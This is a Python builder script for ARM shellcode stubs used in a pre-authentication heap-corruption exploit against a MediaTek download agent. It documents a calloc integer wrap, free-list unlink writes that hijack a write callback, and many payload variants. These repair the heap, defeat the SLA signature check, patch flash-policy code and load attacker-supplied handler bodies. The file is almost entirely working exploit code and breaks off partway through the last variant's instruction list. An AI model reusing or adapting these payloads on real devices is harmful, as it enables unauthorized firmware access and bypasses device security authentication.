#!/usr/bin/env python3
"""Build the small pre-auth stub payloads for the L1 ReadHostFile wrap.

The payload is the chunk the DA reads into the 0xC calloc buffer
(`calloc(1, len+4)` with len = 0xFFFFFFFC).  The user pointer is the free
remainder node itself, so payload[0:4] = R[0], payload[4:8] = R[1],
payload[8:12] = R[2].  The DA's free() then does:

  write#1  *(X + 4) = C        (X = R[0], C = the 0xC chunk node)
  write#2  *(Y)     = C        (Y = R[1]; merge with R: C[1] = Y)
  C[0] = X, C[1] = Y, C[2] = S + 0xC, R[0] = R[1] = 0

and the write callback call right after the handler returns (*0x4006263c)
jumps to C: the words C[0..5] run as ARM (they only touch r2/r7), then the
stub at C+0x18 runs.

Common choices (payload <= 0x40 bytes, spill <= 52 B = the proven window;
the real hole is only ~0x4C bytes, 0x48 payload already failed):
  X = 0x40062638 -> write#1 sets *(0x4006263c) = C   (write callback = C)
  Y = 0x400674e0 -> write#2 sets H[0] = C, merge sets C[1] = H
  S = 0x2000     -> C[2] = 0x200C (the free block size) and the two size
                    words decode as `andeq r2, ...` (r2 only, r0/r1 safe)

The first hijacked write call is the dispatcher's CMD:END write (the ERR
write happens inside the handler BEFORE the buffer is freed).  At that call
the dispatcher holds:
  r6 = 0x400674d4  (address of the cmd-buffer pointer)  -> H = r6 + 0xC
  sb = 0x40062638  (callback struct: [sb] read, [sb+4] write)
  r0 = buf, r1 = len+1 (arguments of the write callback)

modes:
  repair    (stub5, 64 B)  repair the free list (H[1] = C, C[0] = H), mov
            r7,#0 (handler result -> loop stays alive), restore the write
            callback to 0x40009af0 (stub runs once), tail-call the real write.
  register  (stub6, 56 B)  repair + mov r7,#0, restore the write callback,
            then tail-call FUN_4000170c (LR still 0x4000a688) -> the 23
            post-SLA commands get registered; its 23 x 0x20 node allocations
            overwrite the stub itself, so it must not return into it.  The
            CMD:END frame is NOT sent by the stub: the dispatcher's CMD:END
            ack read takes the host's ack (harness --ack-err), then the loop
            sends CMD:START and takes the next command.
  bypass    (stub7, 68 B)  repair + mov r7,#0 + patch the flash-policy handler:
            *(0x40007cf0) = 0xE3A00000 (mov r0,#0) replaces `bmi 0x40007d48`
            -> FUN_40008c54's result is forced to 0, FUN_4000170c() registers
            the 23 post-SLA commands, handler returns 0.  Takes effect on the
            NEXT SET-FLASH-POLICY command (a normal 0x100 upload).

Run: mtkclient/.venv/bin/python brom_da_test/build_l1_stub.py --mode register
"""
import argparse
import struct

from capstone import Cs, CS_ARCH_ARM, CS_MODE_ARM, CS_MODE_LITTLE_ENDIAN

MD = Cs(CS_ARCH_ARM, CS_MODE_ARM | CS_MODE_LITTLE_ENDIAN)

H = 0x400674E0           # free-list sentinel
REAL_WRITE = 0x40009AF0  # original write callback
WRITE_CB_SLOT = 0x4006263C
X = 0x40062638           # X + 4 = WRITE_CB_SLOT
Y = H
S = 0x2000
DST29 = 0x400023C8      # patchcpy29: the dst word
DATA29 = 0           # patchcpy29: the 4 bytes to write

# DA_BR.bin: DA2 = file[0x69814:0xcec28], VA = 0x40000000 + offset
DA_FILE = "brom_da_test/DA_BR.bin"
DA2_OFF = 0x69814
FUN_POST_SLA_REG = 0x4000170C  # registers the 23 post-SLA commands (FUN_4000170c)
PATCH_SITE = 0x40007CF0  # `bmi 0x40007d48` in FUN_40007c04
PATCH_OLD = 0x4A000014   # bmi
PATCH_NEW = 0xE3A00000   # mov r0, #0


def dis(w, addr=0):
    i = list(MD.disasm(struct.pack("<I", w), addr))
    return f"{i[0].mnemonic} {i[0].op_str}" if i else "?"


def ldr_lit(rd, insn_addr, lit_addr):
    imm = lit_addr - (insn_addr + 8)
    assert 0 <= imm < 4096 and imm % 4 == 0, (hex(insn_addr), hex(lit_addr), imm)
    return 0xE59F0000 | (rd << 12) | imm


def add_pc(rd, insn_addr, target_addr):
    """add rd, pc, #imm  (pc = insn_addr + 8; plain 8-bit rotated immediate)."""
    imm = target_addr - (insn_addr + 8)
    for rot in range(16):
        for b in range(256):
            v = b if rot == 0 else ((b >> (2 * rot)) | (b << (32 - 2 * rot))) & 0xFFFFFFFF
            if v == imm:
                return 0xE28F0000 | (rd << 12) | (rot << 8) | b
    raise AssertionError((hex(insn_addr), hex(target_addr), hex(imm)))


def build(mode, x, y, s, hist_skip=False):
    base = 0x40075400               # C (only used for the PC-relative math)
    entry = base + 0x18             # stub entry = C + 0x18
    if mode == "repair":
        lits = [H, REAL_WRITE, WRITE_CB_SLOT]
        l_h, l_w, l_cb = entry + 40, entry + 44, entry + 48
        code = [
            ldr_lit(2, entry + 0x00, l_h),        # ldr r2, =H
            0xE5923000,                           # ldr r3, [r2]        r3 = H[0] = C
            0xE5823004,                           # str r3, [r2, #4]    H[1] = C
            0xE5832000,                           # str r2, [r3]        C[0] = H
            0xE5832004,                           # str r2, [r3, #4]    C[1] = H
            0xE3A07000,                           # mov r7, #0
            ldr_lit(3, entry + 0x18, l_w),        # ldr r3, =REAL_WRITE
            ldr_lit(2, entry + 0x1C, l_cb),       # ldr r2, =WRITE_CB_SLOT
            0xE5823000,                           # str r3, [r2]        restore write cb
            0xE12FFF13,                           # bx r3
        ]
    elif mode == "register":
        # tail-call FUN_4000170c: its 23 node allocations land on C+0xC..
        # and overwrite this stub, so nothing may run afterwards -> LR is
        # never touched (still the dispatcher's 0x4000a688) and the FUN
        # returns straight to the dispatcher.  CMD:END is not sent by the
        # stub; the dispatcher's CMD:END ack read gets the host's ack.
        lits = [REAL_WRITE, FUN_POST_SLA_REG]
        l_real = entry + (4 * (11 if hist_skip else 9))
        l_fn = l_real + 4
        code = [
            0xE286300C,                           # add r3, r6, #0xc    r3 = H
            0xE593C000,                           # ldr r12, [r3]       C
            0xE583C004,                           # str r12, [r3, #4]   H[1] = C
            0xE58C3000,                           # str r3, [r12]       C[0] = H
        ]
        if hist_skip:
            # FUN_40009088 (start record device action history) returns early
            # when [0x40067438] != 0: set it to C (0x40067438 = r6 - 0x9c)
            code += [
                0xE246309C,                       # sub r3, r6, #0x9c   r3 = 0x40067438
                0xE583C000,                       # str r12, [r3]       [0x40067438] = C
            ]
        code += [
            0xE3A07000,                           # mov r7, #0
            ldr_lit(12, entry + (0x1C if hist_skip else 0x14), l_real),
            0xE589C004,                           # str r12, [sb, #4]   restore write cb
            ldr_lit(12, entry + (0x24 if hist_skip else 0x1C), l_fn),
            0xE12FFF1C,                           # bx r12              tail-call, LR kept
        ]
    elif mode == "patch":
        # 60 B (0x3c) patch stub that ALSO sets r7 = 0 (the dispatcher's
        # saved handler result): 0xC0010001 would store 3 at the loop flag
        # [0x400674d0] (0x4000a838) and end the command loop; r7 = 0 keeps
        # the flag 1 so the dispatcher loops for the next command (the
        # patched SET-HOST-INFO handler = our 72 B v6.py body).
        # 12 ins = 48 B + 12 B header = 60 B.  (Repair store dropped.)
        lits = []
        code = [
            0xE92D0003,                           # push {r0, r1}
            0xE286100C,                           # add r1, r6, #0xc       H = &size
            0xE599C000,                           # ldr r12, [sb]          read fn
            0xE30203C8,                           # movw r0, #0x23c8
            0xE3440000,                           # movt r0, #0x4000       dst
            0xE12FFF3C,                           # blx r12                read handler body
            0xE309CAF0,                           # movw r12, #0x9af0
            0xE344C000,                           # movt r12, #0x4000      REAL_WRITE
            0xE589C004,                           # str r12, [sb, #4]      restore write cb
            0xE3A07000,                           # mov r7, #0             result 0 -> loop
            0xE8BD0003,                           # pop {r0, r1}
            0xE12FFF1C,                           # bx r12
        ]
    elif mode == "patchfix":
        # 11 ins = 44 B + 12 B header = 56 B payload (<= 64 B).
        # Reads the 72 B handler body into 0x400023c8, applies the 1-byte
        # dispatcher patch (0x4000a854 movne r0,#3 -> movne r0,#1: any handler
        # error result then leaves the loop flag 1 -> the dispatcher loops),
        # and returns to the handler with lr intact (push {lr} / pop {pc}).
        # The write callback [sb,#4] is NOT restored -> the dispatcher's own
        # CMD:END write re-enters the stub (harness sends one more read frame).
        lits = []
        code = [
            0xE92D4000,                           # push {lr}
            0xE286100C,                           # add r1, r6, #0xc       &size = H
            0xE599C000,                           # ldr ip, [sb]           read fn
            0xE30203C8,                           # movw r0, #0x23c8
            0xE3440000,                           # movt r0, #0x4000        dst
            0xE12FFF3C,                           # blx ip                 read handler body
            0xE50600E8,                           # str r0, [r6, #-0xe8]   0x400673ec = 0 (pending-reboot)
            0xE30A1854,                           # movw r1, #0xa854
            0xE3441000,                           # movt r1, #0x4000
            0xE3A02001,                           # mov r2, #1
            0xE5C12000,                           # strb r2, [r1]          movne r0,#3 -> #1
            0xE8BD8000,                           # pop {pc}
        ]
    elif mode == "patchfix2":
        # 12 ins = 48 B + 12 B header = 60 B payload (<= 64 B).
        # Re-entry safe: &size is the fixed H (0x400674e0) instead of
        # r6 + 0xc, so the stub also works when the write call comes from the
        # dispatcher loop top (0x4000a2cc) where r6 is the message length.
        # No r6-relative store.  Still: read handler body -> strb patch at
        # 0x4000a854 (movne r0,#3 -> #1) -> return with lr.
        lits = []
        code = [
            0xE92D4000,                           # push {lr}
            0xE30714E0,                           # movw r1, #0x74e0
            0xE3441006,                           # movt r1, #0x4006       &size = H
            0xE599C000,                           # ldr ip, [sb]           read fn
            0xE30203C8,                           # movw r0, #0x23c8
            0xE3440000,                           # movt r0, #0x4000        dst
            0xE12FFF3C,                           # blx ip                 read handler body
            0xE30A1854,                           # movw r1, #0xa854
            0xE3441000,                           # movt r1, #0x4000
            0xE3A02001,                           # mov r2, #1
            0xE5C12000,                           # strb r2, [r1]          movne r0,#3 -> #1
            0xE8BD8000,                           # pop {pc}
        ]
    elif mode == "patchfix3":
        # 13 ins = 52 B + 12 B header = 64 B payload (the cap).
        # Single-shot round-2 stub.  It runs ONCE, on the dispatcher's
        # CMD:END write (0x4000a684), where sb = 0x40062638 (the callback
        # struct: [sb] read fn, [sb+4] write fn) - at the loop-top write
        # (0x4000a2cc) sb is only 0x40 (the reply size), so `ldr ip, [sb]`
        # is valid here and the stub must not run a second time:
        #   push {r0, lr} ; mov r1, sp        &size = sp (holds the write
        #                                     call's r0 = a real buffer ptr)
        #   ldr ip, [sb] ; movw/movt r0,#0x23c8 ; blx ip    read 72 B body
        #   mcr p15,0,r0,c7,c5,0 (ICIALLU) + isb sy   the body lands in code
        #                                     memory by DMA; the I-cache is
        #                                     on and holds stale lines
        #   [sb,#4] = REAL_WRITE (0x40009af0)  -> later writes are normal
        #   mov r7, #0                        the dispatcher's r7 (the
        #                                     handler's 0xC0010001) must be 0
        #                                     so the loop flag stays 1
        #   pop {r1, pc}
        lits = []
        code = [
            0xE92D4001,                           # push {r0, lr}
            0xE1A0100D,                           # mov r1, sp             &size = sp
            0xE599C000,                           # ldr ip, [sb]           read fn
            0xE30203C8,                           # movw r0, #0x23c8
            0xE3440000,                           # movt r0, #0x4000        dst
            0xE12FFF3C,                           # blx ip                 read handler body
            0xEE070F15,                           # mcr p15, 0, r0, c7, c5, 0   ICIALLU
            0xF57FF06F,                           # isb sy
            0xE309CAF0,                           # movw ip, #0x9af0
            0xE344C000,                           # movt ip, #0x4000        REAL_WRITE
            0xE589C004,                           # str ip, [sb, #4]       restore write cb
            0xE3A07000,                           # mov r7, #0             keep the loop flag 1
            0xE8BD8002,                           # pop {r1, pc}
        ]
    elif mode == "patchfix4":
        # 11 ins = 44 B + 12 B header = 56 B payload.
        # patchfix3 minus the ICIALLU/ISB (that run went silent right after the
        # CMD:END write; the two remaining new things were the I-cache flush
        # and &size = sp).  Keeps: read via [sb] (valid at the CMD:END write
        # only), restore [sb+4] = REAL_WRITE (never re-entered), mov r7,#0.
        lits = []
        code = [
            0xE92D4001,                           # push {r0, lr}
            0xE1A0100D,                           # mov r1, sp             &size = sp
            0xE599C000,                           # ldr ip, [sb]           read fn
            0xE30203C8,                           # movw r0, #0x23c8
            0xE3440000,                           # movt r0, #0x4000        dst
            0xE12FFF3C,                           # blx ip                 read handler body
            0xE309CAF0,                           # movw ip, #0x9af0
            0xE344C000,                           # movt ip, #0x4000        REAL_WRITE
            0xE589C004,                           # str ip, [sb, #4]       restore write cb
            0xE3A07000,                           # mov r7, #0             keep the loop flag 1
            0xE8BD8002,                           # pop {r1, pc}
        ]
    elif mode == "patchfix5":
        # 12 ins = 48 B + 12 B header = 60 B payload.
        # patchfix4 with the PROVEN &size = H (0x400674e0, value = C) and the
        # proven push {lr} / pop {pc}: read via [sb] (valid at the CMD:END
        # write only) -> restore [sb+4] = REAL_WRITE -> mov r7,#0 -> return.
        lits = []
        code = [
            0xE92D4000,                           # push {lr}
            0xE30714E0,                           # movw r1, #0x74e0
            0xE3441006,                           # movt r1, #0x4006       &size = H
            0xE599C000,                           # ldr ip, [sb]           read fn
            0xE30203C8,                           # movw r0, #0x23c8
            0xE3440000,                           # movt r0, #0x4000        dst
            0xE12FFF3C,                           # blx ip                 read handler body
            0xE309CAF0,                           # movw ip, #0x9af0
            0xE344C000,                           # movt ip, #0x4000        REAL_WRITE
            0xE589C004,                           # str ip, [sb, #4]       restore write cb
            0xE3A07000,                           # mov r7, #0             keep the loop flag 1
            0xE8BD8000,                           # pop {pc}
        ]
    elif mode == "patchfix6":
        # 15 ins = 60 B + 12 B header = 72 B payload.  (0x44/0x48 payload was
        # said to fail, but that probe ran without the free-list repair - see
        # the round-1 stub notes: without it the DA goes silent after the next
        # malloc.)
        # patchfix4/5 + the free-list repair the round-1 register stub did:
        #   after the hijack free-list writes H[0] = C but C[0] = X
        #   (0x40062638) and H[1] is unset -> the next malloc walks C[0] into
        #   the callback struct.  Repair: H[1] = C, C[0] = H (C[1] = H already
        #   from the hijack's Y).  &size = sp so the read fn writes the frame
        #   length into a stack slot and does NOT clobber H[0] = C.
        lits = []
        code = [
            0xE92D4001,                           # push {r0, lr}
            0xE1A0100D,                           # mov r1, sp             &size = sp
            0xE599C000,                           # ldr ip, [sb]           read fn
            0xE30203C8,                           # movw r0, #0x23c8
            0xE3440000,                           # movt r0, #0x4000        dst
            0xE12FFF3C,                           # blx ip                 read handler body
            0xE286300C,                           # add r3, r6, #0xc       r3 = H
            0xE593C000,                           # ldr r12, [r3]          r12 = C = H[0]
            0xE583C004,                           # str r12, [r3, #4]      H[1] = C
            0xE58C3000,                           # str r3, [r12]          C[0] = H
            0xE309CAF0,                           # movw ip, #0x9af0
            0xE344C000,                           # movt ip, #0x4000        REAL_WRITE
            0xE589C004,                           # str ip, [sb, #4]       restore write cb
            0xE3A07000,                           # mov r7, #0             loop flag stays 1
            0xE8BD8002,                           # pop {r1, pc}
        ]
    elif mode == "patchctl":
        # 9 ins = 36 B + 12 B header = 48 B payload.  CONTROL: no read from the
        # host at all - exactly the round-1 register stub minus FUN_4000170c:
        # free-list repair (H[1] = C, C[0] = H), [sb+4] = REAL_WRITE, mov r7,#0,
        # return to the dispatcher (lr intact, no blx in the stub).
        lits = []
        code = [
            0xE286300C,                           # add r3, r6, #0xc       r3 = H
            0xE593C000,                           # ldr r12, [r3]          r12 = C
            0xE583C004,                           # str r12, [r3, #4]      H[1] = C
            0xE58C3000,                           # str r3, [r12]          C[0] = H
            0xE309CAF0,                           # movw ip, #0x9af0
            0xE344C000,                           # movt ip, #0x4000       REAL_WRITE
            0xE589C004,                           # str ip, [sb, #4]       restore write cb
            0xE3A07000,                           # mov r7, #0             keep the loop flag 1
            0xE12FFF1E,                           # bx lr                  back to 0x4000a688
        ]
    elif mode == "patchrd":
        # 16 ins = 64 B + 12 B header = 76 B payload.
        # patchctl (the 48 B control that kept the DA alive) + the host read
        # put in front: read 72 B handler body into 0x400023c8 first, then
        # repair the free list, restore [sb+4] = REAL_WRITE, mov r7,#0, bx lr.
        # (run 9's 72 B patchfix6 died with the same read - to confirm the
        # read itself is the wall when nothing else is new.)
        lits = []
        code = [
            0xE92D4001,                           # push {r0, lr}
            0xE1A0100D,                           # mov r1, sp             &size = sp
            0xE599C000,                           # ldr ip, [sb]           read fn
            0xE30203C8,                           # movw r0, #0x23c8
            0xE3440000,                           # movt r0, #0x4000        dst
            0xE12FFF3C,                           # blx ip                 read handler body
            0xE8BD4001,                           # pop {r0, lr}
            0xE286300C,                           # add r3, r6, #0xc       r3 = H
            0xE593C000,                           # ldr r12, [r3]          r12 = C
            0xE583C004,                           # str r12, [r3, #4]      H[1] = C
            0xE58C3000,                           # str r3, [r12]          C[0] = H
            0xE309CAF0,                           # movw ip, #0x9af0
            0xE344C000,                           # movt ip, #0x4000        REAL_WRITE
            0xE589C004,                           # str ip, [sb, #4]       restore write cb
            0xE3A07000,                           # mov r7, #0             keep the loop flag 1
            0xE12FFF1E,                           # bx lr                  back to the dispatcher
        ]
    elif mode == "patchrd2":
        # 17 ins = 68 B + 12 B header = 80 B payload.
        # patchrd with the read done through the LOW-LEVEL read callback
        # [0x40062650] directly (raw N bytes: no frame header, no mutex, no
        # wrapper) - the host must send the bare 72 B handler body.  Then the
        # same repair + [sb+4] = REAL_WRITE + mov r7,#0 + return.
        lits = []
        code = [
            0xE92D4000,                           # push {lr}
            0xE302C650,                           # movw ip, #0x2650
            0xE344C006,                           # movt ip, #0x4006       &usb_read
            0xE59CC000,                           # ldr ip, [ip]           raw read fn
            0xE30203C8,                           # movw r0, #0x23c8
            0xE3440000,                           # movt r0, #0x4000        dst
            0xE3A01048,                           # mov r1, #0x48           72 B
            0xE12FFF3C,                           # blx ip                 raw read
            0xE286300C,                           # add r3, r6, #0xc       r3 = H
            0xE593C000,                           # ldr r12, [r3]          r12 = C
            0xE583C004,                           # str r12, [r3, #4]      H[1] = C
            0xE58C3000,                           # str r3, [r12]          C[0] = H
            0xE309CAF0,                           # movw ip, #0x9af0
            0xE344C000,                           # movt ip, #0x4000        REAL_WRITE
            0xE589C004,                           # str ip, [sb, #4]       restore write cb
            0xE3A07000,                           # mov r7, #0             keep the loop flag 1
            0xE8BD8000,                           # pop {pc}
        ]
    elif mode == "patchrd3":
        # 17 ins = 68 B + 12 B header = 80 B payload.
        # patchrd2 with the REPAIR moved BEFORE the raw read: if the low-level
        # USB read clobbers r6 (or anything callee-saved) the repair is already
        # done; after the read only the restore uses sb.  Host sends the bare
        # 72 B handler body.
        lits = []
        code = [
            0xE92D4000,                           # push {lr}
            0xE286300C,                           # add r3, r6, #0xc       r3 = H
            0xE593C000,                           # ldr ip, [r3]           ip = C
            0xE583C004,                           # str ip, [r3, #4]       H[1] = C
            0xE58C3000,                           # str r3, [ip]           C[0] = H
            0xE302C650,                           # movw ip, #0x2650
            0xE344C006,                           # movt ip, #0x4006       &usb_read
            0xE59CC000,                           # ldr ip, [ip]           raw read fn
            0xE30203C8,                           # movw r0, #0x23c8
            0xE3440000,                           # movt r0, #0x4000        dst
            0xE3A01048,                           # mov r1, #0x48           72 B
            0xE12FFF3C,                           # blx ip                 raw read
            0xE309CAF0,                           # movw ip, #0x9af0
            0xE344C000,                           # movt ip, #0x4000        REAL_WRITE
            0xE589C004,                           # str ip, [sb, #4]       restore write cb
            0xE3A07000,                           # mov r7, #0             loop flag stays 1
            0xE8BD8000,                           # pop {pc}
        ]
    elif mode == "patchcpy":
        # 19 ins = 76 B + 12 B header = 88 B payload.
        # NO read at all: after the repair the stub copies the 72 B handler
        # body from the hostinfo buffer ([0x4006ca74], filled by a preceding
        # CMD:SET-HOST-INFO) into 0x400023c8 with the DA's own memcpy
        # 0x4004a700(dst, src, len), then restores [sb+4] = REAL_WRITE,
        # r7 = 0, returns.
        lits = []
        code = [
            0xE92D4000,                           # push {lr}
            0xE286300C,                           # add r3, r6, #0xc       r3 = H
            0xE593C000,                           # ldr ip, [r3]           ip = C
            0xE583C004,                           # str ip, [r3, #4]       H[1] = C
            0xE58C3000,                           # str r3, [ip]           C[0] = H
            0xE30203C8,                           # movw r0, #0x23c8
            0xE3440000,                           # movt r0, #0x4000        dst
            0xE30C1A74,                           # movw r1, #0xca74
            0xE3441006,                           # movt r1, #0x4006       &hostinfo ptr
            0xE5911000,                           # ldr r1, [r1]           src
            0xE3A02048,                           # mov r2, #0x48           72 B
            0xE30AC700,                           # movw ip, #0xa700       low
            0xE344C004,                           # movt ip, #0x4004       memcpy
            0xE12FFF3C,                           # blx ip
            0xE309CAF0,                           # movw ip, #0x9af0
            0xE344C000,                           # movt ip, #0x4000        REAL_WRITE
            0xE589C004,                           # str ip, [sb, #4]       restore write cb
            0xE3A07000,                           # mov r7, #0             loop flag stays 1
            0xE8BD8000,                           # pop {pc}
        ]
    elif mode == "patchcpy2":
        # 19 ins = 76 B + 12 B header = 88 B payload.  patchcpy with len 0x50 (80 B
        # NUL-free hand-written handler body brom_da_test/handler_nulfree.bin).
        # NO read at all: after the repair the stub copies the 72 B handler
        # body from the hostinfo buffer ([0x4006ca74], filled by a preceding
        # CMD:SET-HOST-INFO) into 0x400023c8 with the DA's own memcpy
        # 0x4004a700(dst, src, len), then restores [sb+4] = REAL_WRITE,
        # r7 = 0, returns.
        lits = []
        code = [
            0xE92D4000,                           # push {lr}
            0xE286300C,                           # add r3, r6, #0xc       r3 = H
            0xE593C000,                           # ldr ip, [r3]           ip = C
            0xE583C004,                           # str ip, [r3, #4]       H[1] = C
            0xE58C3000,                           # str r3, [ip]           C[0] = H
            0xE30203C8,                           # movw r0, #0x23c8
            0xE3440000,                           # movt r0, #0x4000        dst
            0xE30C1A74,                           # movw r1, #0xca74
            0xE3441006,                           # movt r1, #0x4006       &hostinfo ptr
            0xE5911000,                           # ldr r1, [r1]           src
            0xE3A02050,                           # mov r2, #0x50           80 B (handler_nulfree.bin)
            0xE30AC700,                           # movw ip, #0xa700       low
            0xE344C004,                           # movt ip, #0x4004       memcpy
            0xE12FFF3C,                           # blx ip
            0xE309CAF0,                           # movw ip, #0x9af0
            0xE344C000,                           # movt ip, #0x4000        REAL_WRITE
            0xE589C004,                           # str ip, [sb, #4]       restore write cb
            0xE3A07000,                           # mov r7, #0             loop flag stays 1
            0xE8BD8000,                           # pop {pc}
        ]
    elif mode == "patchcpy3":
        # 22 ins = 88 B + 12 B header = 100 B payload.
        # repair -> decode the hostinfo text (each byte = code + 0x40) into
        # 0x400023c8 -> [sb+4] = REAL_WRITE -> mov r7,#0 -> pop {pc}.
        lits = []
        code = [
            0xE92D4000,                           # push {lr}
            0xE286300C,                           # add r3, r6, #0xc       r3 = H
            0xE593C000,                           # ldr ip, [r3]           ip = C
            0xE583C004,                           # str ip, [r3, #4]       H[1] = C
            0xE58C3000,                           # str r3, [ip]           C[0] = H
            0xE30C0A74,                           # movw r0, #0xca74
            0xE3440006,                           # movt r0, #0x4006       &hostinfo ptr
            0xE5900000,                           # ldr r0, [r0]           src
            0xE30213C8,                           # movw r1, #0x23c8
            0xE3441000,                           # movt r1, #0x4000       dst
            0xE3A02034,                           # mov r2, #0x34          52 bytes
            0xE4D03001,                           # ldrb r3, [r0], #1
            0xE2433040,                           # sub r3, r3, #0x40
            0xE4C13001,                           # strb r3, [r1], #1
            0xE2522001,                           # subs r2, r2, #1
            0x1AFFFFFA,                           # bne loop
            0xE309CAF0,                           # movw ip, #0x9af0
            0xE344C000,                           # movt ip, #0x4000       REAL_WRITE
            0xE589C004,                           # str ip, [sb, #4]       restore write cb
            0xE3A07000,                           # mov r7, #0             loop flag stays 1
            0xE8BD8000,                           # pop {pc}
        ]
    elif mode == "patchcpy4":
        # 24 ins = 96 B + 12 B header = 108 B payload.
        # repair -> decode 60 bytes of ASCII hex-ish ('A'+nibble, 120 chars) from
        # the hostinfo buffer into 0x400023c8 -> [sb+4] = REAL_WRITE -> r7=0.
        lits = []
        code = [
            0xE92D4000,                           # push {lr}
            0xE286300C,                           # add r3, r6, #0xc       r3 = H
            0xE593C000,                           # ldr ip, [r3]           ip = C
            0xE583C004,                           # str ip, [r3, #4]       H[1] = C
            0xE58C3000,                           # str r3, [ip]           C[0] = H
            0xE30C0A74,                           # movw r0, #0xca74
            0xE3440006,                           # movt r0, #0x4006       &hostinfo ptr
            0xE5900000,                           # ldr r0, [r0]           src
            0xE30213C8,                           # movw r1, #0x23c8
            0xE3441000,                           # movt r1, #0x4000       dst
            0xE3A0203C,                           # mov r2, #0x3c          60 bytes
            0xE4D03001,                           # ldrb r3, [r0], #1      hi char
            0xE4D0C001,                           # ldrb ip, [r0], #1      lo char
            0xE2433041,                           # sub r3, r3, #0x41
            0xE24CC041,                           # sub ip, ip, #0x41
            0xE18C3203,                           # orr r3, ip, r3, lsl #4
            0xE4C13001,                           # strb r3, [r1], #1
            0xE2522001,                           # subs r2, r2, #1
            0x1AFFFFF7,                           # bne loop (back 9 insns)
            0xE309CAF0,                           # movw ip, #0x9af0
            0xE344C000,                           # movt ip, #0x4000       REAL_WRITE
            0xE589C004,                           # str ip, [sb, #4]       restore write cb
            0xE3A07000,                           # mov r7, #0             loop flag stays 1
            0xE8BD8000,                           # pop {pc}
        ]
    elif mode == "patchcpy5":
        # 26 ins = 104 B + 12 B header = 116 B payload (at the 0x74 limit).
        # STICKY variant: it never restores [sb+4] = REAL_WRITE - it stays the
        # write callback, writes every call through through REAL_WRITE and sets
        # r7 = 0 every time.  Reason: after the round-2 SET-FLASH-POLICY the
        # handler returns 0xc0010001 (SLA signature wall) and the dispatcher
        # does `if (uVar4 != 0xc0010003 && uVar4 != 0) flag = 3` AFTER the
        # CMD:END write: only a stub that runs as the dispatcher's CMD:END
        # write callback (and sets r7 = 0 there, like round 1) keeps the loop
        # alive.  H = 0x400674e0 is a constant here (no r6 dependence).
        lits = []
        code = [
            0xE92D4003,                           # push {r0, r1, lr}
            0xE30734E0,                           # movw r3, #0x74e0
            0xE3443006,                           # movt r3, #0x4006       H = &free-list
            0xE593C000,                           # ldr ip, [r3]           C = H[0]
            0xE583C004,                           # str ip, [r3, #4]       H[1] = C
            0xE58C3000,                           # str r3, [ip]           C[0] = H
            0xE30C0A74,                           # movw r0, #0xca74
            0xE3440006,                           # movt r0, #0x4006       &hostinfo ptr
            0xE5900000,                           # ldr r0, [r0]           src
            0xE30213C8,                           # movw r1, #0x23c8
            0xE3441000,                           # movt r1, #0x4000       dst
            0xE3A0203C,                           # mov r2, #0x3c          60 bytes
            0xE4D03001,                           # ldrb r3, [r0], #1      hi char
            0xE4D0C001,                           # ldrb ip, [r0], #1      lo char
            0xE2433041,                           # sub r3, r3, #0x41
            0xE24CC041,                           # sub ip, ip, #0x41
            0xE18C3203,                           # orr r3, ip, r3, lsl #4
            0xE4C13001,                           # strb r3, [r1], #1
            0xE2522001,                           # subs r2, r2, #1
            0x1AFFFFF7,                           # bne loop
            0xE8BD0003,                           # pop {r0, r1}
            0xE309CAF0,                           # movw ip, #0x9af0
            0xE344C000,                           # movt ip, #0x4000       REAL_WRITE
            0xE12FFF3C,                           # blx ip                 write through
            0xE3A07000,                           # mov r7, #0             loop flag stays 1
            0xE8BD8000,                           # pop {pc}
        ]
    elif mode == "patchcpy6":
        # 25 ins = 100 B + 12 B header = 112 B payload.
        # One-shot, runs as the dispatcher's CMD:END write callback (the write
        # is dropped, the stub returns straight to 0x4000a688): repair H, decode
        # the 60 B hex hostinfo into 0x400023c8, [sb+4] = REAL_WRITE, r7 = 0
        # (the handler returned 0xc0010001 - the SLA signature wall - so the
        # dispatcher would set the loop flag to 3; r7 = 0 keeps it 1), return.
        # (The 0x4000a5ec code patch of the first patchcpy6 was useless: that
        # instruction has already run before the CMD:END write - run 36.)
        lits = []
        code = [
            0xE92D4003,                           # push {r0, r1, lr}
            0xE286300C,                           # add r3, r6, #0xc       H
            0xE593C000,                           # ldr ip, [r3]           C = H[0]
            0xE583C004,                           # str ip, [r3, #4]       H[1] = C
            0xE58C3000,                           # str r3, [ip]           C[0] = H
            0xE30C0A74,                           # movw r0, #0xca74
            0xE3440006,                           # movt r0, #0x4006       &hostinfo ptr
            0xE5900000,                           # ldr r0, [r0]           src
            0xE30213C8,                           # movw r1, #0x23c8
            0xE3441000,                           # movt r1, #0x4000       dst
            0xE3A0203C,                           # mov r2, #0x3c          60 bytes
            0xE4D03001,                           # ldrb r3, [r0], #1
            0xE4D0C001,                           # ldrb ip, [r0], #1
            0xE2433041,                           # sub r3, r3, #0x41
            0xE24CC041,                           # sub ip, ip, #0x41
            0xE18C3203,                           # orr r3, ip, r3, lsl #4
            0xE4C13001,                           # strb r3, [r1], #1
            0xE2522001,                           # subs r2, r2, #1
            0x1AFFFFF7,                           # bne loop
            0xE309CAF0,                           # movw ip, #0x9af0
            0xE344C000,                           # movt ip, #0x4000       REAL_WRITE
            0xE589C004,                           # str ip, [sb, #4]       restore write cb
            0xE3A07000,                           # mov r7, #0             loop flag stays 1
            0xE8BD0003,                           # pop {r0, r1}
            0xE8BD8000,                           # pop {pc}               -> 0x4000a688
        ]
    elif mode == "patchcpy7":
        # 12 ins + 1 literal = 52 B + 12 B header = 64 B payload (the proven
        # window).  NO free-list repair (no room): copy the 60 B handler body
        # from the hostinfo buffer ([0x4006ca74]) to 0x400023c8 with the DA's
        # own memcpy (0x4004a700) as a tail call (memcpy returns straight to
        # LR = 0x4000a688, the dispatcher's read after the dropped CMD:END
        # write), restore the write callback, r7 = 0 so the loop stays alive.
        # Build with --s 0x1c000 (the same header word as the working register
        # stub l1_stub6_hs_payload.bin).
        lits = [0x4004A700]
        code = [
            0xE30203C8,                           # movw r0, #0x23c8
            0xE3440000,                           # movt r0, #0x4000       dst
            0xE30C1A74,                           # movw r1, #0xca74
            0xE3441006,                           # movt r1, #0x4006       &hostinfo ptr
            0xE5911000,                           # ldr r1, [r1]           src
            0xE3A02078,                           # mov r2, #0x78          120 hex chars
            0xE3A07000,                           # mov r7, #0             loop stays 1
            0xE309CAF0,                           # movw ip, #0x9af0
            0xE344C000,                           # movt ip, #0x4000       REAL_WRITE
            0xE589C004,                           # str ip, [sb, #4]       restore write cb
            0xE59FC000,                           # ldr ip, [pc, #0]       literal = memcpy
            0xE12FFF1C,                           # bx ip                  tail-call memcpy
